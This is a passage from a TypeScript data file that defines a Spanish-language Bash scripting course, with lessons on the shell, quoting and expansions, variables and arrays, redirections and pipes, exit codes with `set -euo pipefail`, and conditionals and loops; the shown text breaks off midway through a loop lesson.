import type { Track } from "../types";

/**
 * Template literal "crudo" para código de shell: conserva las barras invertidas tal cual
 * (`\n`, `\.`, `\t`). Solo hay que escribir `\${` para obtener `${` y `` \` `` para un backtick.
 */
const sh = (s: TemplateStringsArray): string => s.raw.join("").replace(/\\(?=\$\{|`)/g, "");

const track: Track = {
  slug: "bash",
  title: "Bash y shell scripting de cero a producción",
  description:
    "Aprende a usar la terminal con criterio y a escribir scripts de Bash robustos, legibles y seguros, como los que se mantienen en equipos de plataforma y DevOps.",
  kind: "tecnologia",
  icon: "🐚",
  skillIds: ["bash"],
  lessons: [
    // ───────────────────────────── Fundamentos ─────────────────────────────
    {
      slug: "bash-shell-terminal-y-primeros-comandos",
      title: "La shell, la terminal y tus primeros comandos",
      summary:
        "Entiende qué es una shell, cómo encuentra y ejecuta comandos, la diferencia entre builtins y programas, y escribe tu primer script de Bash.",
      skillId: "bash",
      level: "principiante",
      minutes: 14,
      module: "Fundamentos",
      blocks: [
        {
          type: "p",
          text: "La **terminal** es la ventana donde escribes; la **shell** es el programa que interpreta lo que escribes. Cuando abres una terminal en Linux o macOS, normalmente se lanza Bash o Zsh. La shell lee una línea, la divide en palabras, aplica expansiones, busca el comando y lo ejecuta como un proceso hijo. Entender ese ciclo es lo que separa a quien copia comandos de Stack Overflow de quien sabe por qué funcionan.",
        },
        { type: "h2", text: "Bash, sh y Zsh: no son lo mismo" },
        {
          type: "list",
          items: [
            "**`sh`** es el estándar POSIX. En Debian y Ubuntu, `/bin/sh` es `dash`, una shell mínima y rápida sin arrays ni `[[ ]]`.",
            "**Bash** (versión 5.2 o superior en distribuciones actuales) es la shell de scripting más común en servidores, CI y contenedores. Añade arrays, `[[ ]]`, aritmética y muchas expansiones.",
            "**Zsh** es la shell interactiva por defecto en macOS. Es compatible en gran parte, pero tiene diferencias (por ejemplo, no divide variables sin comillas). Escribe tus scripts para Bash aunque uses Zsh a diario.",
          ],
        },
        {
          type: "callout",
          tone: "warning",
          text: "macOS incluye Bash 3.2 por motivos de licencia. Si tus scripts usan arrays asociativos o `mapfile`, instala un Bash moderno con Homebrew y usa `#!/usr/bin/env bash` para que se encuentre en el `PATH`.",
        },
        { type: "h2", text: "Anatomía de un comando" },
        {
          type: "p",
          text: "Un comando simple tiene un nombre, opciones y argumentos: `ls -la /var/log`. Las opciones cortas empiezan con un guion (`-l`), las largas con dos (`--all`) y, por convención, `--` marca el fin de las opciones: todo lo que va después es un argumento aunque empiece por guion. Para saber qué es cada cosa, la shell decide en este orden: alias, palabras reservadas, funciones, **builtins** y, por último, programas externos buscados en los directorios de `PATH`.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`type cd        # cd is a shell builtin
type ls        # ls is aliased to 'ls --color=auto' (en muchas distros)
type -a printf # builtin y también /usr/bin/printf
command -v jq  # ruta del programa, o nada si no existe

echo "$PATH" | tr ':' '\n'   # directorios donde se buscan programas
help read      # ayuda de un builtin
man grep       # manual de un programa externo`,
          caption: "`type` y `command -v` te dicen qué va a ejecutar realmente la shell.",
        },
        {
          type: "p",
          text: "La diferencia importa: un builtin como `cd` se ejecuta dentro de la propia shell (por eso puede cambiar su directorio actual), mientras que un programa externo corre en un proceso nuevo y no puede modificar el estado de la shell que lo lanzó. Por la misma razón, `export` y `source` son builtins.",
        },
        { type: "h2", text: "Moverte con soltura" },
        {
          type: "list",
          items: [
            "`Ctrl+R` busca en el historial; `Ctrl+A` y `Ctrl+E` saltan al inicio y al final de la línea.",
            "`Tab` autocompleta comandos, rutas y, con `bash-completion`, subcomandos de `git` o `kubectl`.",
            "`!!` repite el último comando y `!$` reutiliza su último argumento (`sudo !!` es un clásico).",
            "`cd -` vuelve al directorio anterior y `pushd`/`popd` gestionan una pila de directorios.",
          ],
        },
        { type: "h2", text: "Tu primer script" },
        {
          type: "p",
          text: "Un script es un archivo de texto con comandos. La primera línea, el **shebang**, le indica al kernel qué intérprete usar. Después necesitas permiso de ejecución. Si lo invocas con `bash script.sh` el shebang se ignora; con `./script.sh` se respeta.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`#!/usr/bin/env bash
# saludo.sh — imprime un saludo y algo de contexto
set -euo pipefail

nombre=\${1:-mundo}
printf 'Hola, %s\n' "$nombre"
printf 'Hoy es %s y estás en %s\n' "$(date +%F)" "$PWD"
printf 'Bash %s\n' "$BASH_VERSION"`,
        },
        {
          type: "code",
          lang: "bash",
          code: sh`chmod +x saludo.sh
./saludo.sh Ada
# Hola, Ada
# Hoy es 2026-12-15 y estás en /home/ada/proyectos
# Bash 5.2.37(1)-release`,
          caption: "Ejecución del script con un argumento.",
        },
        {
          type: "p",
          text: "Fíjate en dos hábitos que repetiremos en toda la ruta: `printf` en lugar de `echo` (su comportamiento es predecible con cualquier texto) y comillas dobles alrededor de cada expansión. La línea `set -euo pipefail` activa un modo más estricto que veremos a fondo en el módulo intermedio.",
        },
        {
          type: "callout",
          tone: "tip",
          text: "Cuando un comando te sorprenda, prueba `set -x` en la terminal: Bash mostrará cada línea ya expandida, con un `+` delante, antes de ejecutarla. Desactívalo con `set +x`.",
        },
      ],
      keyTakeaways: [
        "La terminal muestra; la shell interpreta, expande y lanza procesos.",
        "Escribe scripts para Bash con `#!/usr/bin/env bash`; `sh` en Debian es `dash` y no tiene sus extensiones.",
        "`type` y `command -v` revelan si algo es alias, builtin, función o programa del `PATH`.",
        "Los builtins como `cd` o `export` cambian el estado de la shell; los programas externos no pueden.",
      ],
    },
    {
      slug: "bash-comillas-y-expansiones",
      title: "Comillas y expansiones: cómo lee Bash cada línea",
      summary:
        "Aprende el orden de las expansiones de Bash, cuándo usar comillas simples o dobles y por qué la división en palabras causa tantos bugs.",
      skillId: "bash",
      level: "principiante",
      minutes: 18,
      module: "Fundamentos",
      blocks: [
        {
          type: "p",
          text: "La mayoría de los bugs de shell no son de lógica: son de **expansión**. Antes de ejecutar un comando, Bash transforma la línea en varias pasadas. Si conoces el orden y el papel de las comillas, puedes predecir exactamente qué argumentos recibirá cada programa. Si no, tus scripts funcionarán hasta que alguien cree un archivo con un espacio en el nombre.",
        },
        { type: "h2", text: "El orden de las expansiones" },
        {
          type: "list",
          ordered: true,
          items: [
            "**Llaves**: `archivo.{txt,md}` se convierte en `archivo.txt archivo.md`; `{1..5}` genera secuencias.",
            "**Tilde**: `~` se convierte en tu directorio personal.",
            "**Parámetros y variables** (`$x`, `${x}`), **sustitución de comandos** (`$(cmd)`) y **aritmética** (`$((1+2))`), de izquierda a derecha.",
            "**División en palabras**: el resultado de las expansiones anteriores **sin comillas** se corta usando los caracteres de `IFS` (espacio, tabulador y salto de línea).",
            "**Globbing**: las palabras con `*`, `?` o `[...]` se reemplazan por los nombres de archivo que coinciden.",
            "**Eliminación de comillas**: se quitan las comillas que no son parte de un resultado.",
          ],
        },
        {
          type: "p",
          text: "Los pasos 4 y 5 son los peligrosos, y solo se aplican a expansiones **sin comillas**. Por eso la regla de oro de Bash es: pon comillas dobles alrededor de toda expansión, salvo que quieras explícitamente dividir o hacer glob.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`archivo="informe final *.txt"

ls $archivo     # ls recibe: informe, final y TODOS los .txt del directorio
ls "$archivo"   # ls recibe un solo argumento: "informe final *.txt"

contar() { echo "$#"; }
contar $archivo    # 3 o más, según los archivos que haya
contar "$archivo"  # 1`,
          caption: "La función `contar` muestra cuántos argumentos llegan realmente.",
        },
        { type: "h2", text: "Comillas simples, dobles y ANSI-C" },
        {
          type: "list",
          items: [
            "**Simples** `'...'`: todo es literal, sin excepciones. No puedes incluir una comilla simple dentro (ciérrala, escápala y vuelve a abrir: `'It'\\''s'`).",
            "**Dobles** `\"...\"`: permiten `$variable`, `$(comando)`, `$((aritmética))` y `\\` antes de `$`, backtick, `\"` y `\\`. Impiden la división en palabras y el globbing.",
            "**ANSI-C** `$'...'`: interpreta secuencias como `\\n`, `\\t` o `\\x41`. Útil para separadores: `IFS=$'\\t'`.",
            "Sin comillas: se aplican todas las expansiones, incluida la división y el glob.",
          ],
        },
        {
          type: "code",
          lang: "bash",
          code: sh`usuario=ana
echo 'Hola $usuario'        # Hola $usuario
echo "Hola $usuario"        # Hola ana
echo "Hoy: $(date +%A)"     # Hoy: martes
echo "Total: $(( 3 * 7 ))"  # Total: 21
printf '%s\n' $'col1\tcol2' # col1<TAB>col2
echo "\${usuario}_backup"    # ana_backup (las llaves delimitan el nombre)`,
        },
        {
          type: "callout",
          tone: "info",
          text: "Las comillas se pueden concatenar: `\"$dir\"/'nombre con $'.txt` es una sola palabra. No hace falta que toda la palabra use el mismo tipo de comilla.",
        },
        { type: "h2", text: "Sustitución de comandos" },
        {
          type: "p",
          text: "`$(comando)` ejecuta el comando en un subshell y se reemplaza por su salida estándar, **sin los saltos de línea finales**. Prefiere `$(...)` a los backticks: se puede anidar sin escapes y se lee mejor. Y ponla entre comillas: `version=\"$(git describe --tags)\"`. En una asignación simple las comillas no son estrictamente necesarias, pero en argumentos sí.",
        },
        {
          type: "p",
          text: "Un caso que muerde a todo el mundo: la sustitución de comandos dentro de comillas dobles conserva los saltos de línea internos, pero sin comillas se convierten en separadores. `echo $(cat lista.txt)` imprime todo en una línea; `echo \"$(cat lista.txt)\"` respeta el formato original. Lo mismo ocurre con cualquier variable que contenga varias líneas, como la salida de `git status --short` guardada para procesarla después.",
        },
        { type: "h2", text: "Globbing: comodines de archivos" },
        {
          type: "p",
          text: "`*` coincide con cualquier secuencia, `?` con un carácter y `[abc]` con uno del conjunto. Por defecto, si un patrón no coincide con nada, Bash lo deja **literal**: `rm *.bak` sin archivos `.bak` intentará borrar un archivo llamado `*.bak`. Con `shopt -s nullglob` el patrón desaparece; con `shopt -s failglob` es un error. El modo `globstar` habilita `**` recursivo.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`shopt -s nullglob globstar
for f in src/**/*.sh; do
  printf 'revisando %s\n' "$f"
done

backups=( *.bak )
echo "Hay \${#backups[@]} backups"   # 0 si no hay, gracias a nullglob`,
        },
        {
          type: "callout",
          tone: "warning",
          text: "Nunca recorras la salida de `ls` con `for f in $(ls)`. Los nombres con espacios se rompen y los que contienen `*` se vuelven a expandir. Usa el glob directamente: `for f in *`.",
        },
      ],
      keyTakeaways: [
        "Bash expande en orden: llaves, tilde, variables/comandos/aritmética, división en palabras, glob y quitar comillas.",
        "La división en palabras y el glob solo afectan a expansiones sin comillas: entrecomilla siempre `\"$var\"`.",
        "Comillas simples = literal; dobles = expanden variables pero protegen espacios; `$'...'` interpreta escapes.",
        "Usa `$(...)` en lugar de backticks y globs directos en lugar de parsear `ls`.",
      ],
    },
    {
      slug: "bash-variables-arrays-y-parametros",
      title: "Variables, arrays y expansión de parámetros",
      summary:
        "Domina variables de shell y de entorno, valores por defecto, manipulación de cadenas sin procesos externos y arrays indexados y asociativos.",
      skillId: "bash",
      level: "principiante",
      minutes: 18,
      module: "Fundamentos",
      blocks: [
        {
          type: "p",
          text: "En Bash todas las variables son cadenas, aunque puedas operar con ellas como enteros. No se declaran: se crean al asignarlas, **sin espacios alrededor del `=`**. Lo potente no está en las variables en sí, sino en la **expansión de parámetros**, un mini lenguaje para dar valores por defecto, validar y recortar cadenas sin lanzar `sed` ni `cut`.",
        },
        { type: "h2", text: "Variables de shell y de entorno" },
        {
          type: "p",
          text: "Una variable recién creada solo existe en la shell actual. Con `export` pasa al **entorno** y la heredan los procesos hijos. También puedes definir una variable solo para un comando poniéndola delante: `LC_ALL=C sort datos.txt`. Por convención, las variables de entorno van en MAYÚSCULAS y las locales de un script en minúsculas, para no pisar `PATH`, `HOME` o `USER` por accidente.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`ciudad="Bogotá"          # variable de shell
export APP_ENV=staging   # variable de entorno
bash -c 'echo "$ciudad|$APP_ENV"'   # |staging  (el hijo no ve ciudad)

TZ=UTC date +%H:%M       # TZ solo para este comando
readonly VERSION=1.4.0   # constante: reasignarla es un error
declare -i n=5; n+=3     # entero: n vale 8
echo "$n"`,
        },
        { type: "h2", text: "Valores por defecto y validación" },
        {
          type: "list",
          items: [
            "`${x:-def}`: usa `def` si `x` no existe o está vacía (no modifica `x`).",
            "`${x:=def}`: igual, pero además asigna `def` a `x`.",
            "`${x:?mensaje}`: si `x` no existe o está vacía, imprime el mensaje en stderr y termina el script.",
            "`${x:+alt}`: devuelve `alt` solo si `x` tiene valor; útil para flags opcionales.",
            "Sin los dos puntos (`${x-def}`) solo se considera el caso «no existe», no el de «vacía».",
          ],
        },
        {
          type: "code",
          lang: "bash",
          code: sh`puerto=\${PORT:-8080}
destino=\${1:?uso: deploy.sh <entorno>}
args=( --region "\${REGION:-us-east-1}" \${DEBUG:+--verbose} )`,
          caption: "Patrones típicos de configuración por entorno.",
        },
        { type: "h2", text: "Manipular cadenas sin procesos externos" },
        {
          type: "code",
          lang: "bash",
          code: sh`ruta="/var/log/nginx/access.log.gz"
echo "\${#ruta}"            # 28  (longitud)
echo "\${ruta##*/}"         # access.log.gz  (como basename)
echo "\${ruta%/*}"          # /var/log/nginx (como dirname)
echo "\${ruta%.gz}"         # /var/log/nginx/access.log
echo "\${ruta%%.*}"         # /var/log/nginx/access
echo "\${ruta/nginx/caddy}" # primera aparición reemplazada
echo "\${ruta//\//:}"        # :var:log:nginx:access.log.gz
echo "\${ruta:5:3}"         # log (desde el índice 5, 3 caracteres)
nombre="ada"; echo "\${nombre^}"   # Ada  (\${x^^} todo mayúsculas, \${x,,} minúsculas)`,
          caption: "`#` y `##` recortan por delante (corto/largo); `%` y `%%` por detrás.",
        },
        {
          type: "p",
          text: "Estas expansiones son mucho más rápidas que lanzar `basename` o `sed` dentro de un bucle de miles de iteraciones, porque no crean procesos. Para transformaciones complejas sobre archivos enteros, en cambio, `sed` y `awk` siguen siendo la herramienta correcta.",
        },
        { type: "h2", text: "Arrays indexados" },
        {
          type: "p",
          text: "Un array es la forma correcta de guardar **listas de argumentos**. Guardar varios argumentos en una cadena y luego expandirla sin comillas es frágil; un array preserva cada elemento exactamente.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`opciones=( -a -v --exclude "node_modules" --exclude "mis datos" )
opciones+=( --delete )
echo "\${#opciones[@]}"          # 7 elementos
echo "\${opciones[1]}"           # -v
rsync "\${opciones[@]}" src/ backup/   # cada elemento, una palabra

mapfile -t lineas < hosts.txt   # una línea por elemento, sin el \n
for h in "\${lineas[@]}"; do ping -c1 -W1 "$h" >/dev/null && echo "$h ok"; done`,
        },
        {
          type: "callout",
          tone: "warning",
          text: "`\"${arr[@]}\"` expande cada elemento como una palabra; `\"${arr[*]}\"` los une en una sola cadena con el primer carácter de `IFS`. Casi siempre quieres `@` y casi nunca sin comillas.",
        },
        { type: "h2", text: "Arrays asociativos" },
        {
          type: "code",
          lang: "bash",
          code: sh`declare -A puertos=( [web]=80 [api]=8080 )
puertos[db]=5432
for svc in "\${!puertos[@]}"; do      # claves (orden no garantizado)
  printf '%-4s -> %s\n' "$svc" "\${puertos[$svc]}"
done
[[ -v puertos[cache] ]] || echo "cache no definido"`,
        },
        {
          type: "p",
          text: "Los arrays asociativos requieren `declare -A` y Bash 4 o superior. El orden de iteración no está definido: si necesitas orden, ordena las claves con `sort`. No existen arrays anidados; si tus datos lo necesitan, probablemente sea momento de pasar a Python o de usar `jq` con JSON.",
        },
        {
          type: "p",
          text: "Un último detalle práctico: los arrays no se pueden exportar al entorno. Si un proceso hijo necesita una lista, pásala como argumentos (`\"${arr[@]}\"`) o serialízala en una variable con un separador que no aparezca en los datos. Y recuerda que `$@` dentro de un script o función es, a efectos prácticos, el array de argumentos posicionales: lo verás en la lección de funciones.",
        },
      ],
      keyTakeaways: [
        "Asigna sin espacios (`x=1`); `export` pasa variables al entorno de los procesos hijos.",
        "`${x:-def}`, `${x:?msg}` y `${x:+alt}` resuelven valores por defecto y validaciones en una línea.",
        "`#`, `##`, `%`, `%%` y `/` manipulan cadenas sin crear procesos.",
        "Guarda listas de argumentos en arrays y expándelos con `\"${arr[@]}\"`.",
      ],
    },
    {
      slug: "bash-redirecciones-pipes-y-descriptores",
      title: "Redirecciones, pipes y descriptores de archivo",
      summary:
        "Controla stdin, stdout y stderr con redirecciones, here-docs, pipes y sustitución de procesos, y evita las trampas de los subshells.",
      skillId: "bash",
      level: "principiante",
      minutes: 16,
      module: "Fundamentos",
      blocks: [
        {
          type: "p",
          text: "La filosofía Unix se basa en programas pequeños que leen texto y escriben texto. Lo que los une son los **descriptores de archivo** y los **pipes**. Todo proceso nace con tres descriptores abiertos: `0` (stdin), `1` (stdout) y `2` (stderr). Redirigir es simplemente cambiar a dónde apunta cada uno antes de ejecutar el comando.",
        },
        { type: "h2", text: "Redirecciones básicas" },
        {
          type: "code",
          lang: "bash",
          code: sh`cmd > salida.txt      # stdout a archivo (lo trunca)
cmd >> salida.txt     # stdout al final del archivo
cmd 2> errores.txt    # stderr a archivo
cmd > todo.log 2>&1   # stdout y stderr al mismo archivo
cmd &> todo.log       # atajo de Bash para lo anterior
cmd < entrada.txt     # stdin desde archivo
cmd 2>/dev/null       # descartar errores
cmd > /dev/null 2>&1  # silencio total; solo importa el código de salida`,
        },
        {
          type: "p",
          text: "El orden importa porque las redirecciones se procesan de izquierda a derecha. `cmd > f 2>&1` primero apunta stdout a `f` y luego copia stderr a donde está stdout: ambos al archivo. En cambio, `cmd 2>&1 > f` copia stderr a la terminal (donde estaba stdout en ese momento) y después mueve solo stdout al archivo.",
        },
        {
          type: "callout",
          tone: "tip",
          text: "Los mensajes de diagnóstico de tus scripts deben ir a stderr: `echo \"error: falta el archivo\" >&2`. Así quien use tu script puede redirigir los datos de stdout sin mezclarlos con avisos.",
        },
        { type: "h2", text: "Here-docs y here-strings" },
        {
          type: "p",
          text: "Un **here-doc** pasa un bloque de texto como stdin. Si el delimitador va entre comillas (`<<'EOF'`), el contenido es literal; sin comillas, se expanden variables. Con `<<-` se eliminan los tabuladores iniciales, útil dentro de funciones indentadas. Un **here-string** (`<<<`) pasa una sola cadena.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`cat > /etc/myapp/config.env <<EOF
APP_ENV=$entorno
GENERADO=$(date -u +%FT%TZ)
EOF

cat <<'EOF' > instalar.sh
echo "Esto no se expande: $HOME"
EOF

read -r usuario dominio <<< "\${correo/@/ }"
grep -c error <<< "$salida_del_test"`,
        },
        { type: "h2", text: "Pipes y lo que pasa por debajo" },
        {
          type: "p",
          text: "`a | b` conecta stdout de `a` con stdin de `b`. Ambos procesos arrancan **a la vez** y el kernel gestiona un buffer entre ellos (64 KiB en Linux). Si `b` lee lento, `a` se bloquea al llenarse el buffer; si `b` termina antes, `a` recibe `SIGPIPE` al intentar escribir. Para pasar stderr por el pipe usa `a 2>&1 | b` o el atajo `a |& b`.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`# Las 5 IPs con más peticiones en un access log
awk '{print $1}' access.log | sort | uniq -c | sort -rn | head -n 5

# Guardar y ver a la vez
./build.sh 2>&1 | tee build.log

# Escribir un archivo de root desde un usuario con sudo
echo "vm.swappiness=10" | sudo tee /etc/sysctl.d/99-swap.conf > /dev/null`,
          caption: "`sudo echo x > archivo` no funciona: la redirección la hace tu shell, sin privilegios. `tee` resuelve el problema.",
        },
        { type: "h2", text: "La trampa del subshell" },
        {
          type: "p",
          text: "Cada componente de un pipeline corre en un **subshell**. Las variables que modifiques dentro de un `while` alimentado por un pipe desaparecen al terminar. La solución es redirigir la entrada al bucle o usar **sustitución de procesos**, que presenta la salida de un comando como si fuera un archivo (`/dev/fd/63`).",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`total=0
grep -v '^#' hosts.txt | while read -r h; do total=$((total + 1)); done
echo "$total"   # 0: el while corrió en un subshell

total=0
while read -r h; do total=$((total + 1)); done < <(grep -v '^#' hosts.txt)
echo "$total"   # el valor correcto

diff <(sort a.txt) <(sort b.txt)   # comparar sin archivos temporales`,
        },
        { type: "h2", text: "Descriptores propios" },
        {
          type: "p",
          text: "Puedes abrir descriptores adicionales con `exec`. Es útil para escribir un log sin repetir la redirección en cada línea, o para leer de dos fuentes a la vez. Ciérralos con `exec 3>&-` cuando termines.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`exec 3>> /var/log/deploy.log
echo "inicio $(date -u +%T)" >&3
# ... trabajo ...
echo "fin" >&3
exec 3>&-`,
        },
        {
          type: "p",
          text: "Un uso muy común en producción es redirigir **toda** la salida del script a la vez, sin perderla de la terminal: `exec > >(tee -a /var/log/backup.log) 2>&1` al inicio hace que cada línea posterior quede registrada. Y si quieres proteger un archivo de sobrescrituras accidentales con `>`, activa `set -o noclobber`; cuando de verdad quieras truncarlo, usa `>|`.",
        },
      ],
      keyTakeaways: [
        "Todo proceso tiene stdin (0), stdout (1) y stderr (2); redirigir es cambiar a dónde apuntan.",
        "Las redirecciones se aplican de izquierda a derecha: `> f 2>&1` no es lo mismo que `2>&1 > f`.",
        "Los mensajes de error de tus scripts van a stderr con `>&2`.",
        "Los pipelines crean subshells; usa `done < <(cmd)` para conservar variables del bucle.",
      ],
    },

    // ───────────────────────────── Intermedio ─────────────────────────────
    {
      slug: "bash-codigos-de-salida-y-modo-estricto",
      title: "Códigos de salida y modo estricto con set -euo pipefail",
      summary:
        "Aprende cómo Bash señala el éxito y el fallo, qué hace realmente set -euo pipefail, sus excepciones y cómo manejar errores de forma explícita.",
      skillId: "bash",
      level: "intermedio",
      minutes: 18,
      module: "Intermedio",
      blocks: [
        {
          type: "p",
          text: "En la shell no hay excepciones: cada comando termina con un **código de salida** entre 0 y 255. El 0 significa éxito y cualquier otro valor, algún tipo de fallo. Por defecto Bash **ignora** los fallos y sigue con la siguiente línea, lo que convierte un `cd` fallido seguido de `rm -rf *` en un desastre. Esta lección te enseña a hacer que tus scripts fallen pronto y con claridad.",
        },
        { type: "h2", text: "Leer y combinar códigos de salida" },
        {
          type: "code",
          lang: "bash",
          code: sh`grep -q "^ana:" /etc/passwd
echo $?          # 0 si encontró, 1 si no, 2 si hubo un error

mkdir -p build && cd build && cmake ..   # cada paso solo si el anterior tuvo éxito
ping -c1 -W1 db.interna || echo "db inaccesible" >&2
! grep -q TODO main.go                   # invierte el resultado

if curl -fsS "$URL" -o /tmp/respuesta.json; then
  echo "descargado"
else
  rc=$?
  echo "curl falló con código $rc" >&2
  exit "$rc"
fi`,
        },
        {
          type: "list",
          items: [
            "Convenciones comunes: `1` error general, `2` uso incorrecto, `126` no ejecutable, `127` comando no encontrado.",
            "`128 + N` indica que el proceso murió por la señal N: `130` es Ctrl+C (SIGINT) y `137` es SIGKILL, típico del OOM killer o de `docker stop` tras el timeout.",
            "Tus scripts deben terminar con `exit 0` implícito al éxito y con un código distinto de cero documentado al fallar.",
          ],
        },
        { type: "h2", text: "El modo estricto" },
        {
          type: "p",
          text: "La línea `set -euo pipefail` al inicio de un script activa tres opciones que, juntas, eliminan la mayoría de fallos silenciosos:",
        },
        {
          type: "list",
          items: [
            "**`-e` (errexit)**: termina el script cuando un comando falla, salvo en los contextos exceptuados que verás abajo.",
            "**`-u` (nounset)**: expandir una variable no definida es un error. Atrapa erratas como `$NOMBER` y argumentos olvidados.",
            "**`-o pipefail`**: el código de un pipeline es el del último comando que falló, no solo el del último. Sin esto, `curl ... | jq .` «tiene éxito» aunque `curl` falle.",
          ],
        },
        {
          type: "code",
          lang: "bash",
          code: sh`#!/usr/bin/env bash
set -euo pipefail

dir=\${1:?uso: limpiar.sh <directorio>}
cd -- "$dir"          # si falla, el script termina aquí y no borra nada
rm -rf -- ./tmp/*

# Con -u, comprueba argumentos opcionales con un valor por defecto:
nivel=\${2:-info}`,
        },
        { type: "h2", text: "Las excepciones de set -e" },
        {
          type: "p",
          text: "`set -e` no es un manejo de errores completo. Se desactiva en la condición de `if`, `while` y `until`, en cualquier comando de una lista `&&` o `||` excepto el último y en comandos negados con `!`. Además, dentro de una función llamada en uno de esos contextos, se ignora en **todo** su cuerpo. Y `local x=$(cmd)` oculta el fallo de `cmd`, porque el código que se evalúa es el de `local`.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`set -e

comprobar() {
  false          # con set -e debería abortar...
  echo "sigo aquí"
}
if comprobar; then echo "ok"; fi   # imprime "sigo aquí" y "ok"

obtener() {
  local token
  token=$(vault read -field=token secret/app)   # separa declaración y asignación
  printf '%s' "$token"
}`,
          caption: "Declara `local` en una línea y asigna en otra para no perder el código de salida.",
        },
        {
          type: "callout",
          tone: "warning",
          text: "Comandos como `grep` devuelven 1 cuando no encuentran nada, lo cual no es un error. Con `set -e` y `pipefail`, un `grep` sin resultados aborta el script. Decide explícitamente: `grep patron archivo || true`, o mejor, maneja el caso con un `if`.",
        },
        { type: "h2", text: "Mensajes útiles con trap ERR" },
        {
          type: "p",
          text: "Para depurar en CI, un `trap` sobre la pseudo-señal `ERR` puede indicar qué línea y qué comando fallaron. Con `set -E` (errtrace) el trap también se hereda en funciones y subshells.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`set -Eeuo pipefail
trap 'echo "error en línea $LINENO: $BASH_COMMAND (código $?)" >&2' ERR

die() { printf 'error: %s\n' "$*" >&2; exit 1; }
[[ -f config.yaml ]] || die "no existe config.yaml en $PWD"`,
        },
        {
          type: "p",
          text: "El modo estricto es una red de seguridad, no un sustituto del pensamiento: los comandos cuyo fallo es esperado deben tratarse explícitamente y los críticos deben comprobarse con mensajes claros. Un script que falla pronto, en la línea correcta y con un mensaje que explica qué falta, ahorra horas de depuración en producción.",
        },
      ],
      keyTakeaways: [
        "Código 0 es éxito; `128+N` indica muerte por señal (130 Ctrl+C, 137 SIGKILL).",
        "`set -euo pipefail` aborta ante fallos, variables no definidas y fallos dentro de pipelines.",
        "`set -e` se ignora en condiciones de `if`, en listas `&&`/`||` y oculta fallos en `local x=$(cmd)`.",
        "Trata explícitamente los fallos esperados (`grep` sin coincidencias) y usa `die` y `trap ERR` para mensajes claros.",
      ],
    },
    {
      slug: "bash-condicionales-y-bucles",
      title: "Condicionales y bucles en Bash",
      summary:
        "Escribe condiciones correctas con [[ ]], (( )) y case, y recorre archivos, líneas y rangos con for y while sin caer en los errores clásicos.",
      skillId: "bash",
      level: "intermedio",
      minutes: 17,
      module: "Intermedio",
      blocks: [
        {
          type: "p",
          text: "En Bash, `if` no evalúa expresiones booleanas: ejecuta un **comando** y mira su código de salida. `[` es en realidad un comando (también `/usr/bin/[`), `[[` es una palabra reservada de Bash y `((` evalúa aritmética. Entender esto explica por qué hacen falta espacios alrededor de los corchetes y por qué `if grep -q ...` funciona sin corchetes.",
        },
        { type: "h2", text: "[[ ]] frente a [ ]" },
        {
          type: "p",
          text: "En scripts de Bash usa `[[ ]]`. No aplica división en palabras ni glob a las variables (aunque entrecomillarlas sigue siendo buena costumbre), admite `&&` y `||` dentro, comparación con patrones (`==` con glob) y expresiones regulares (`=~`). Reserva `[ ]` para scripts POSIX que deban correr en `dash` o `sh`.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`archivo=\${1:-}
if [[ -z $archivo ]]; then
  echo "uso: $0 <archivo>" >&2; exit 2
elif [[ ! -f $archivo ]]; then
  echo "no existe: $archivo" >&2; exit 1
elif [[ $archivo == *.gz ]]; then
  zcat -- "$archivo" | wc -l
else
  wc -l < "$archivo"
fi

version="v2.14.3"
if [[ $version =~ ^v([0-9]+)\.([0-9]+)\.([0-9]+)$ ]]; then
  echo "mayor=\${BASH_REMATCH[1]} menor=\${BASH_REMATCH[2]}"
fi`,
        },
        {
          type: "list",
          items: [
            "Cadenas: `-z` (vacía), `-n` (no vacía), `==`, `!=`, `<` y `>` (orden lexicográfico).",
            "Archivos: `-e` existe, `-f` archivo regular, `-d` directorio, `-r`/`-w`/`-x` permisos, `-s` no vacío, `-L` enlace simbólico, `a -nt b` más nuevo que.",
            "Números dentro de `[[ ]]`: `-eq`, `-lt`, `-ge`... Pero para aritmética es más claro `(( ))`.",
          ],
        },
        {
          type: "callout",
          tone: "warning",
          text: "Con `=~`, no pongas la regex entre comillas: `[[ $x =~ \"^a.*\" ]]` la convierte en texto literal. Guárdala en una variable (`re='^a.*'`) y usa `[[ $x =~ $re ]]`.",
        },
        { type: "h2", text: "Aritmética con (( ))" },
        {
          type: "code",
          lang: "bash",
          code: sh`intentos=0
max=5
while (( intentos < max )); do
  (( intentos++ )) || true   # ojo: (( 0 )) devuelve 1; con set -e aborta
  if curl -fsS http://localhost:8080/health > /dev/null; then break; fi
  sleep $(( 2 ** intentos ))  # backoff exponencial: 2, 4, 8...
done
(( intentos < max )) || { echo "el servicio no arrancó" >&2; exit 1; }`,
          caption: "Bash solo maneja enteros; para decimales usa `awk` o `bc`.",
        },
        { type: "h2", text: "case para patrones" },
        {
          type: "code",
          lang: "bash",
          code: sh`case \${1:-} in
  start|up)   iniciar ;;
  stop)       detener ;;
  -h|--help)  uso; exit 0 ;;
  *.tar.gz)   tar -xzf "$1" ;;
  "")         uso >&2; exit 2 ;;
  *)          echo "comando desconocido: $1" >&2; exit 2 ;;
esac`,
        },
        { type: "h2", text: "Bucles for" },
        {
          type: "code",
          lang: "bash",
          code: sh`for f in logs/*.log; do      # glob: seguro con espacios
  [[ -e $f ]] || continue     # si no hubo coincidencias (sin nullglob)
  gzip -- "$f"
done

for env in dev staging prod; do echo "desplegando en $env"; done
for i in {1..10}; do printf '%02d\n' "$i"; done
for (( i = 0; i < \${#hosts[@]}; i++ )); do echo "$i: \${hosts[i]}"; done`,
        },
        { type: "h2", text: "Leer línea a línea con while" },
        {
          type: "p",
